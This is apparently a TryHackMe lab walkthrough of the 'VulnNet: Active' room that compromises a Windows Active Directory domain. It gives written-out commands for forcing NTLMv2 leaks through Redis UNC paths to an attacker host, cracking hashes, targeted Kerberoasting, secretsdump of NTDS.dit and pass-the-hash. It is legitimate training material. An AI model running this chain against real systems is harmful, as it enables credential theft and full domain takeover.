# VulnNet: Active (Difficulty: Medium)

> **Room Link:** https://tryhackme.com/room/vulnnetactive
> **Platform:** TryHackMe
> **OS:** Windows (Active Directory)
> **Objective:** Compromise the domain and retrieve user + root flags

---

## Room Overview / Description

VulnNet: Active is a Windows-based room centred around Active Directory (AD) enumeration and exploitation. You will work through a realistic corporate environment, abusing misconfigured services and weak credentials to escalate from an unauthenticated attacker to full **Domain Admin**.

**What you will learn:**
- SMB enumeration and share analysis
- Redis exploitation for unauthenticated RCE
- Capturing and cracking NTLMv2 hashes
- BloodHound-based AD path analysis
- Abusing `GenericWrite` ACL permissions
- Kerberoasting and ASREPRoasting concepts
- Domain privilege escalation via targeted Kerberoast + Pass-the-Hash

---

## Enumeration / Reconnaissance

### 1. Nmap — Full Port Scan

Start with a comprehensive scan. Windows AD environments expose many ports, so scan the full range:

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap_full.txt MACHINE_IP
```

**Key open ports (expected):**

```text
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.46
445/tcp   open  microsoft-ds  Windows Server SMB
6379/tcp  open  redis         Redis key-value store
9999/tcp  open  http          ?
```

> **Why this matters:** Port 6379 (Redis) is unusual in a corporate environment and immediately stands out as a potential misconfiguration. Redis should never be internet-facing without authentication.

---

### 2. SMB Enumeration

Enumerate SMB shares without credentials first (null session):

```bash
smbclient -L \\\\MACHINE_IP\\ -N
```

List accessible shares and attempt to connect to readable ones:

```bash
smbclient \\\\MACHINE_IP\\VulnNet-Business-Anonymous -N
smbclient \\\\MACHINE_IP\\VulnNet-Enterprise-Anonymous -N
```

Recursively download all files from accessible shares:

```bash
smbclient \\\\MACHINE_IP\\VulnNet-Business-Anonymous -N \
  -c "recurse ON; prompt OFF; mget *"
```

**What to look for:**
- Documents containing usernames, email addresses, or naming conventions
- Internal memos hinting at software, infrastructure, or credentials
- Any `.txt`, `.docx`, or config files

Review everything you download. Internal documents often reveal AD usernames, which are gold for later attacks.

```bash
grep -r "@" .          # Find email addresses / usernames
grep -ri "password" .  # Look for credential hints
```

---

### 3. Redis Enumeration

Redis running unauthenticated on port 6379 is a critical finding. Connect directly:

```bash
redis-cli -h MACHINE_IP
```

Basic reconnaissance inside Redis:

```bash
MACHINE_IP:6379> INFO server       # Version, OS, config file path
MACHINE_IP:6379> CONFIG GET *      # Dump all config (if permitted)
MACHINE_IP:6379> KEYS *            # List all keys
MACHINE_IP:6379> GET <keyname>     # Read a specific key's value
```

> **Why Redis is dangerous here:** With no authentication, an attacker can read stored data, or — on some configurations — write files to disk using `CONFIG SET dir` and `CONFIG SET dbfilename`, enabling webshell drops or SSH key injection. In this room, we leverage it differently via responder.

---

### 4. Forcing an NTLMv2 Hash via Redis

Redis can be used to make the server initiate an outbound network connection back to us. If the server is Windows, this connection attempt will include the machine's NTLMv2 credentials — which we can capture.

**Step 1 — Start Responder on your TryHackMe VPN interface:**

```bash
sudo responder -I tun0 -v
```

**Step 2 — Use Redis to load a module from a UNC path (your attacking machine):**

```bash
redis-cli -h MACHINE_IP
MACHINE_IP:6379> eval "dofile('//YOUR_TUN0_IP/share')" 0
```

Or use the `MODULE LOAD` UNC path trick:

```bash
MACHINE_IP:6379> MODULE LOAD \\\\YOUR_TUN0_IP\\share\\shell.so
```

Either command forces the Windows host to attempt to authenticate to your machine over SMB. Responder intercepts this handshake and prints the NTLMv2 hash.

**Expected Responder capture:**

```text
[SMB] NTLMv2-SSP Client   : MACHINE_IP
[SMB] NTLMv2-SSP Username : VULNNET\enterprise-security
[SMB] NTLMv2-SSP Hash     : enterprise-security::VULNNET:aaaaaaaaaaaaaaaa:...
```

Save the full hash string to a file:

```bash
echo 'enterprise-security::VULNNET:<full_hash_string>' > hash.txt
```

---

### 5. Cracking the NTLMv2 Hash

Use Hashcat with mode 5600 (NTLMv2):

```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

Or John the Ripper:

```bash
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Result:** Password cracked for `enterprise-security`.

> 🔑 Note the credentials — you will use them throughout the rest of the room.

---

## Gaining Initial Access / Foothold

### 6. Validating Credentials & SMB Access

Verify the credentials work:

```bash
crackmapexec smb MACHINE_IP -u 'enterprise-security' -p '<password>'
```

A `[+]` response confirms valid credentials. Now re-enumerate SMB with authenticated access — previously hidden shares may now be visible:

```bash
smbclient -L \\\\MACHINE_IP\\ -U 'enterprise-security'
crackmapexec smb MACHINE_IP -u 'enterprise-security' -p '<password>' --shares
```

Check for any newly accessible shares and download their contents.

---

### 7. Gaining a Shell via Evil-WinRM

With valid domain credentials, attempt WinRM (Windows Remote Management):

```bash
evil-winrm -i MACHINE_IP -u 'enterprise-security' -p '<password>'
```

> **If this succeeds**, you have an interactive PowerShell session on the box. Navigate to the user's Desktop and grab the user flag:

```powershell
cd C:\Users\enterprise-security\Desktop
type user.txt
```

> 🚩 **User flag found!**

---

## Active Directory Enumeration

### 8. BloodHound Collection

With a foothold established, enumerate the entire domain using SharpHound (the BloodHound data collector). Upload it to the target via Evil-WinRM:

```powershell
# In your Evil-WinRM session:
upload /opt/SharpHound.exe C:\Windows\Temp\SharpHound.exe
cd C:\Windows\Temp
.\SharpHound.exe -c All --zipfilename bloodhound_data.zip
download bloodhound_data.zip
```

**On your attacking machine, start BloodHound:**

```bash
sudo neo4j start
bloodhound &
```

Import the zip file via the BloodHound GUI (drag-and-drop). Then search for your compromised user `enterprise-security` and click **"Outbound Object Control"** to see what permissions it holds over other AD objects.

> **Key BloodHound query to run:**  
> *"Shortest Paths to Domain Admins"* — this visualises every exploitable path to full domain compromise.

---

### 9. Identifying the Attack Path

BloodHound will reveal that `enterprise-security` has **GenericWrite** over another user account (commonly a service account in this room, such as `a-whitehat`).

**GenericWrite** means we can write to certain attributes of that object — including `msDS-SupportedEncryptionTypes` or `servicePrincipalName` (SPN). Writing an SPN to a user account enables **Targeted Kerberoasting**: we set the SPN ourselves, request a Kerberos TGS ticket for it, then crack the hash offline.

---

## Privilege Escalation

### 10. Targeted Kerberoasting via GenericWrite

**Step 1 — Add a fake SPN to the target user:**

Use PowerView (upload via Evil-WinRM):

```powershell
# Upload PowerView
upload /opt/PowerView.ps1 C:\Windows\Temp\PowerView.ps1
Import-Module C:\Windows\Temp\PowerView.ps1

# Set a fake SPN on the target account
Set-DomainObject -Identity a-whitehat -Set @{serviceprincipalname='vulnnet/domainadmin'}
```

Or use `targetedKerberoast.py` from your Linux machine directly:

```bash
python3 targetedKerberoast.py \
  -d vulnnet.local \
  -u 'enterprise-security' \
  -p '<password>' \
  --request-user a-whitehat
```

**Step 2 — Extract the Kerberos TGS hash:**

If done via PowerView, request the ticket and extract:

```powershell
Get-DomainSPNTicket -Identity a-whitehat -OutputFormat Hashcat
```

**Step 3 — Crack the TGS hash offline:**

Save the `$krb5tgs$...` hash to `tgs.txt`, then:

```bash
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt --force
```

> ⏱️ Kerberoast hashes are slower to crack than NTLM — ensure rockyou.txt is your wordlist of choice here.

**Result:** Password cracked for `a-whitehat`.

---

### 11. Checking a-whitehat's Privileges

The `a-whitehat` account name suggests it is an admin-level account. Verify:

```bash
crackmapexec smb MACHINE_IP -u 'a-whitehat' -p '<cracked_password>'
```

Look for `(Pwn3d!)` in the output — this indicates the user has local admin rights and CrackMapExec can dump secrets.

---

### 12. Dumping the Domain — Secretsdump

With local admin or Domain Admin credentials, use `secretsdump.py` to extract all hashes from the domain controller:

```bash
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  vulnnet.local/a-whitehat:'<password>'@MACHINE_IP
```

This will dump:
- Local SAM hashes
- LSA secrets
- **NTDS.dit** — the full domain hash database including `Administrator`

**Expected output (trimmed):**

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT_HASH>:::
...
```

> ⚠️ **This is a high-impact command.** In a real engagement, always confirm scope before running secretsdump. Here it is the intended path to root.

---

### 13. Pass-the-Hash as Administrator

You do not need to crack the Administrator NT hash — you can authenticate directly with it using Pass-the-Hash:

```bash
evil-winrm -i MACHINE_IP \
  -u 'Administrator' \
  -H '<NT_HASH>'
```

You now have a shell as **Domain Administrator**.

---

## Post-Exploitation / Finding Flags

### 14. Root Flag

Navigate to the Administrator's Desktop:

```powershell
cd C:\Users\Administrator\Desktop
type root.txt
```

> 🚩 **Root flag found! Domain fully compromised.**

---

### Optional — Explore the Domain Controller

While you have DA access, you can explore what a real post-exploitation phase looks like:

```powershell
# Check all domain admins
net group "Domain Admins" /domain

# List all domain computers
Get-ADComputer -Filter * | Select-Object Name

# Check Group Policy Objects
Get-GPO -All
```

---

## Flags / Answers

| Flag | Location | Method |
|------|----------|--------|
| **User Flag** | `C:\Users\enterprise-security\Desktop\user.txt` | NTLMv2 capture → crack → Evil-WinRM |
| **Root Flag** | `C:\Users\Administrator\Desktop\root.txt` | GenericWrite → Targeted Kerberoast → Secretsdump → PTH |

> *(Actual flag values intentionally omitted — part of the challenge!)*

---

## Tools Summary

| Tool | Purpose |
|------|---------|
| `nmap` | Port/service discovery |
| `smbclient` / `crackmapexec` | SMB enumeration and validation |
| `redis-cli` | Unauthenticated Redis access |
| `Responder` | NTLMv2 hash capture |
| `hashcat` / `john` | Offline hash cracking |
| `evil-winrm` | Remote PowerShell via WinRM |
| `BloodHound` + `SharpHound` | AD privilege path visualisation |
| `PowerView` | AD object manipulation |
| `secretsdump.py` (Impacket) | Domain credential extraction |

---

## Learning Outcomes / Key Takeaways

1. **Exposed Redis = Critical Risk** — An unauthenticated Redis instance on a Windows host can be abused to force outbound NTLM authentication, handing an attacker valid domain credentials with nothing but a Responder listener.

2. **NTLMv2 is crackable** — Unlike Kerberos tickets, NTLMv2 challenge-response hashes are susceptible to offline dictionary attacks. Strong, unique passwords are the only real mitigation.

3. **BloodHound changes everything** — Manual AD enumeration is slow and error-prone. BloodHound visualises complex privilege relationships in seconds and reveals escalation paths a human would likely miss.

4. **ACL abuse is underestimated** — `GenericWrite`, `WriteDACL`, and `GenericAll` permissions are rarely audited in production environments, yet they provide near-complete control over target objects.

5. **Targeted Kerberoasting is surgical** — Unlike standard Kerberoasting (which requests tickets for all SPNs), the targeted variant allows you to assign an SPN to any account you have `GenericWrite` over, making any account a Kerberoast candidate.

6. **Pass-the-Hash avoids cracking entirely** — In Windows environments, the NT hash alone is sufficient for authentication over many protocols. Obtaining a hash is functionally equivalent to obtaining a password.

7. **Secretsdump is the endgame** — Once you have local admin or DA on the DC, `secretsdump` extracts every credential in the domain. From here, the entire forest is accessible.

---

## Room Completed! 🎉

You have walked through a full Active Directory compromise chain:

```
SMB Recon → Redis Abuse → NTLMv2 Capture → Hash Crack
→ Evil-WinRM Foothold → BloodHound AD Mapping
→ GenericWrite → Targeted Kerberoast → Secretsdump → DA
```

This attack path closely mirrors real-world AD penetration tests and is excellent preparation for certifications such as **OSCP**, **CRTP**, or **CEH**. Understanding each link in the chain — and the defensive controls that would break it — is how you level up from attacker to security engineer.
